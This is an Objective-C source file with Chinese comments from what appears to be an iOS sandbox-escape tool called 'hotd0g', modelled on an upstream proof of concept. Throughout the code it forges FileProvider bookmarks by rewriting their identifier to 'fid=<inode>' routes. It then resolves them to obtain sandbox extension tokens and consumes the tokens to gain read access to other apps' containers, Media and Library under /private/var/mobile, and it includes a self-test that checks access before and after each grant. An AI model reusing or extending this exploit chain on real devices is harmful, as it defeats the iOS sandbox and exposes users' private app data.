/// 载体 = 一个真正的 provider 书签，里面带着 CloudDocs 的 blob。
/// 2.0.3 只有一条路：直接 bookmark /Library/Mobile Documents。可那条路径要能被
/// lstat 才能做书签，沙盒里未必放行；上游 PoC 是先用一次直接书签解析把 Library
/// 的访问签下来，再去 bookmark 里面的目录。这里按这个顺序来，并多试几个目录。
static NSArray<NSString *> *WCHCarrierCandidates(void) {
    return @[
        @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs",
        @"/private/var/mobile/Library/Mobile Documents",
        @"/private/var/mobile/Media",
    ];
}

static BOOL WCHLoadCarrier(void) {
    if (WCHCarrierState == 1 && WCHCarrier) return YES;
    if (WCHCarrierState == 2) return NO;
    if (WCHCarrierState == 3) return NO;   // 正在加载：阻断 fid 路由绕回来的递归
    WCHCarrierState = 3;

    NSString *failure = nil;
    // 第一步：把 Library 签下来（直连书签 → 失败再 fid），让后面的 bookmark 读得到。
    int64_t libraryHandle = WCHotd0gGrantDirect(@"/private/var/mobile/Library", &failure);
    if (libraryHandle < 0) {
        WCHLog(@"library bootstrap via direct bookmark failed (%@), trying inode route", failure ?: @"?");
        libraryHandle = WCHotd0gGrantByInode(@"/private/var/mobile/Library", &failure);
    }
    WCHLog(@"library bootstrap: %@ (%@)", libraryHandle >= 0 ? @"ok" : @"failed", failure ?: @"?");

    for (NSString *candidate in WCHCarrierCandidates()) {
        NSData *bookmark = WCHBookmarkFor(candidate, &failure);
        if (!bookmark.length) {
            WCHLog(@"carrier %@: bookmark failed (%@)", candidate, failure ?: @"?");
            continue;
        }
        NSData *record = WCHRecordFor(bookmark, 0x2070);
        if (!record.length) {
            WCHLog(@"carrier %@: no FileProvider identifier", candidate);
            continue;
        }
        NSString *identifier = [[NSString alloc] initWithData:record encoding:NSUTF8StringEncoding];
        NSArray<NSString *> *parts = [identifier componentsSeparatedByString:@"/"];
        if (parts.count < 5 || !parts[1].length) {
            WCHLog(@"carrier %@: unexpected identifier %@", candidate, identifier);
            continue;
        }
        WCHCarrier = @{@"bookmark": bookmark, @"blob": parts[1]};
        WCHCarrierState = 1;
        WCHLog(@"carrier ready from %@ (blob %lu chars)", candidate, (unsigned long)parts[1].length);
        return YES;
    }

    if (libraryHandle < 0) {
        // 还没有任何 Library 访问权限，下次再试，别把状态钉死。
        WCHCarrierState = 0;
    } else {
        WCHCarrierState = 2;
    }
    return NO;
}

#pragma mark - 对外

static NSString *WCHLastLadder;   // 最近一次授权的完整过程，写进弹窗/诊断

static int64_t WCHotd0gGrantWithinBudget(NSString *path, NSString **method);

int64_t WCHotd0gGrant(NSString *path, NSString **method) {
    if (method) *method = nil;
    [WCHLock() lock];
    NSDate *began = [NSDate date];
    // 2.0.3 在这里给失败加 60 秒退避，而第一个调用往往就是枚举前的探测：它一失败，
    // 之后 60 秒内所有授权都直接返回 -15，用户重试也没用。退避去掉。
    int64_t result = WCHotd0gGrantWithinBudget(path, method);
    WCHLastCost = -[began timeIntervalSinceNow];
    [WCHLock() unlock];
    return result;
}

static int64_t WCHotd0gGrantWithinBudget(NSString *path, NSString **method) {
    if (method) *method = nil;
    NSString *target = WCHNormalized(path);
    if (!WCHotd0gCanReach(target)) {
        if (method) *method = @"outside reach (/private/var/mobile/{Containers,Media,Library})";
        return -9;
    }

    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:20.0];
    NSMutableArray<NSString *> *trail = [NSMutableArray array];
    int64_t last = -12;

    typedef int64_t (^Attempt)(NSString **reason);
    NSMutableArray<Attempt> *attempts = [NSMutableArray array];

    // Library 先走 fid：直连书签也能用，但 Library 的 inode 号段小、扫一遍就有，
    // 比逐个穿越便宜；两条都保底。
    BOOL isLibrary = [target isEqualToString:@"/private/var/mobile/Library"] ||
                     [target hasPrefix:@"/private/var/mobile/Library/"];
    if (isLibrary) {
        [attempts addObject:^int64_t(NSString **reason) { return WCHotd0gGrantByInode(target, reason); }];
        [attempts addObject:^int64_t(NSString **reason) { return WCHotd0gGrantDirect(target, reason); }];
    } else {
        [attempts addObject:^int64_t(NSString **reason) { return WCHotd0gGrantDirect(target, reason); }];
        [attempts addObject:^int64_t(NSString **reason) { return WCHotd0gGrantTraversal(target, reason); }];
        [attempts addObject:^int64_t(NSString **reason) { return WCHotd0gGrantByInode(target, reason); }];
    }

    NSArray<NSString *> *names = isLibrary ? @[@"direct-inode", @"direct-bookmark"]
                                           : @[@"direct-bookmark", @"photos-traversal", @"direct-inode"];
    for (NSUInteger i = 0; i < attempts.count; i++) {
        if ([deadline timeIntervalSinceNow] <= 0.5) {
            [trail addObject:@"budget exhausted, skipping the remaining routes"];
            break;
        }
        NSString *reason = nil;
        int64_t handle = attempts[i](&reason);
        [trail addObject:[NSString stringWithFormat:@"%@: %@", names[i], reason ?: (handle >= 0 ? @"ok" : @"?")]];
        if (handle >= 0) {
            WCHLastLadder = [trail componentsJoinedByString:@"; "];
            return handle;
        }
        last = handle;
    }
    WCHLastLadder = [trail componentsJoinedByString:@"; "];
    if (method) *method = WCHLastLadder;
    WCHLog(@"all routes failed for %@: %@", target, WCHLastLadder ?: @"?");
    return last;
}

/// LocalStorage 的 `fid=<inode>` 子路由：给自己的 inode 就能让它解析成那条路径。
int64_t WCHotd0gGrantFID(int64_t inode, NSString **method) {
    if (method) *method = nil;
    if (!WCHLoadCarrier()) {
        if (method) *method = @"no provider carrier";
        return -10;
    }
    NSString *identifier = [NSString stringWithFormat:@"fp:/%@/com.apple.FileProvider.LocalStorage//fid=%lld",
                            WCHCarrier[@"blob"], inode];
    NSString *rewriteError = nil;
    NSData *forged = WCHRewriteKey(WCHCarrier[@"bookmark"], 0x2070,
                                   [identifier dataUsingEncoding:NSUTF8StringEncoding], &rewriteError);
    if (!forged) {
        if (method) *method = [NSString stringWithFormat:@"rewrite failed: %@", rewriteError ?: @"?"];
        return -11;
    }
    NSData *scope = nil;
    NSString *url = nil;
    NSString *failure = nil;
    if (!WCHResolve(forged, &url, &scope, &failure, 3.0) || !scope.length) {
        if (method) *method = failure ?: @"no scope token";
        return -12;
    }
    int64_t handle = WCHConsumeToken(scope);
    if (handle < 0) {
        if (method) *method = @"token would not consume";
        return -13;
    }
    if (method) *method = url ?: @"ok";
    return handle;
}

void WCHotd0gRelease(int64_t handle) {
    if (handle < 0) return;
    typedef int (*release_fn)(int64_t);
    static release_fn release;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        void *sandbox = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        release = sandbox ? (release_fn)dlsym(sandbox, "sandbox_extension_release") : NULL;
    });
    if (release) release(handle);
}

void WCHotd0gReset(void) {
    if (WCHConnection) [WCHConnection invalidate];
    WCHConnection = nil;
    WCHProxy = nil;
    WCHConnectionState = 0;
    WCHCarrier = nil;
    WCHCarrierState = 0;
    WCHProviderRoot = nil;
    WCHProviderRootState = 0;
}

#pragma mark - 诊断

static NSString *WCHDescribeAccess(NSString *path) {
    struct stat info;
    if (lstat(path.fileSystemRepresentation, &info) != 0) {
        return [NSString stringWithFormat:@"lstat errno=%d (%s)", errno, strerror(errno)];
    }
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) return [NSString stringWithFormat:@"open errno=%d (%s)", errno, strerror(errno)];
    NSUInteger entries = 0;
    DIR *dir = fdopendir(fd);
    if (!dir) { close(fd); return @"opens but cannot list"; }
    struct dirent *entry;
    while ((entry = readdir(dir)) != NULL && entries < 100000) entries++;
    closedir(dir);
    return [NSString stringWithFormat:@"lists %lu entries", (unsigned long)entries];
}

/// 逐条把这条通道的每一步都跑一遍并写下来。侧载版出问题时，这一份文本就是全部线索。
NSString *WCHotd0gSelfTest(void) {
    [WCHLock() lock];
    NSMutableString *out = [NSMutableString string];
    [out appendString:@"── hotd0g ──\n"];
    [out appendFormat:@"service: %@\n", WCHServiceName];

    BOOL connected = WCHConnect();
    [out appendFormat:@"connect: %@ (strategy %ld/%ld, options=0x%lx, arity=%ld, control=%@)\n",
        connected ? @"ok" : @"FAILED", (long)WCHStrategyIndex + 1, (long)WCHStrategyCount,
        (unsigned long)(WCHStrategies[WCHStrategyIndex].privileged ? 0x1000 : 0),
        (long)WCHReplyArity, WCHControlNote ?: @"-"];

    [out appendFormat:@"Mobile Documents: %@\n", WCHDescribeAccess(@"/private/var/mobile/Library/Mobile Documents")];
    [out appendFormat:@"carrier: %@\n",
        WCHLoadCarrier() ? [NSString stringWithFormat:@"ready (%@, blob %lu chars)",
                            WCHCarrier[@"blob"] ? @"blob" : @"?", (unsigned long)[WCHCarrier[@"blob"] length]]
                         : @"FAILED"];

    NSString *root = WCHPhotosRoot();
    [out appendFormat:@"PhotosFileProvider root: %@\n", root ?: @"unknown"];

    NSArray<NSString *> *probes = @[
        @"/private/var/mobile/Containers",
        @"/private/var/mobile/Containers/Data/Application",
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Library",
    ];
    for (NSString *probe in probes) {
        [out appendFormat:@"\n%@\n  before: %@\n", probe, WCHDescribeAccess(probe)];
        NSString *reason = nil;
        int64_t handle = WCHotd0gGrantWithinBudget(probe, &reason);
        [out appendFormat:@"  grant: %@ (%@)\n", handle >= 0 ? @"ok" : @"failed", reason ?: @"?"];
        [out appendFormat:@"  after:  %@\n", WCHDescribeAccess(probe)];
        if (handle >= 0) WCHotd0gRelease(handle);
    }
    [out appendFormat:@"\nlast ladder: %@\n", WCHLastLadder ?: @"-"];
    [WCHLock() unlock];
    return out;
}

NSString *WCHotd0gDiagnostics(void) {
    NSMutableString *out = [NSMutableString string];
    [out appendFormat:@"service: %@\n", WCHServiceName];
    [out appendFormat:@"connection: %@\n",
        WCHConnectionState == 1 ? @"ready" : (WCHConnectionState == 2 ? @"failed" : @"not tried")];
    [out appendFormat:@"strategy: %ld/%ld\n", (long)WCHStrategyIndex + 1, (long)WCHStrategyCount];
    [out appendFormat:@"reply arity: %ld\n", (long)WCHReplyArity];
    [out appendFormat:@"control call: %@\n", WCHControlNote ?: @"not tried"];
    [out appendFormat:@"last grant cost: %.2fs\n", WCHLastCost];
    [out appendFormat:@"carrier: %@\n",
        WCHCarrierState == 1 ? @"ready (real provider blob)"
                             : (WCHCarrierState == 2 ? @"failed" : @"not tried")];
    [out appendFormat:@"PhotosFileProvider root: %@\n", WCHPhotosRoot() ?: @"unknown"];
    [out appendFormat:@"last ladder: %@\n", WCHLastLadder ?: @"-"];
    [out appendString:@"reach: /private/var/mobile/{Containers,Media,Library}\n"];
    return out;
}
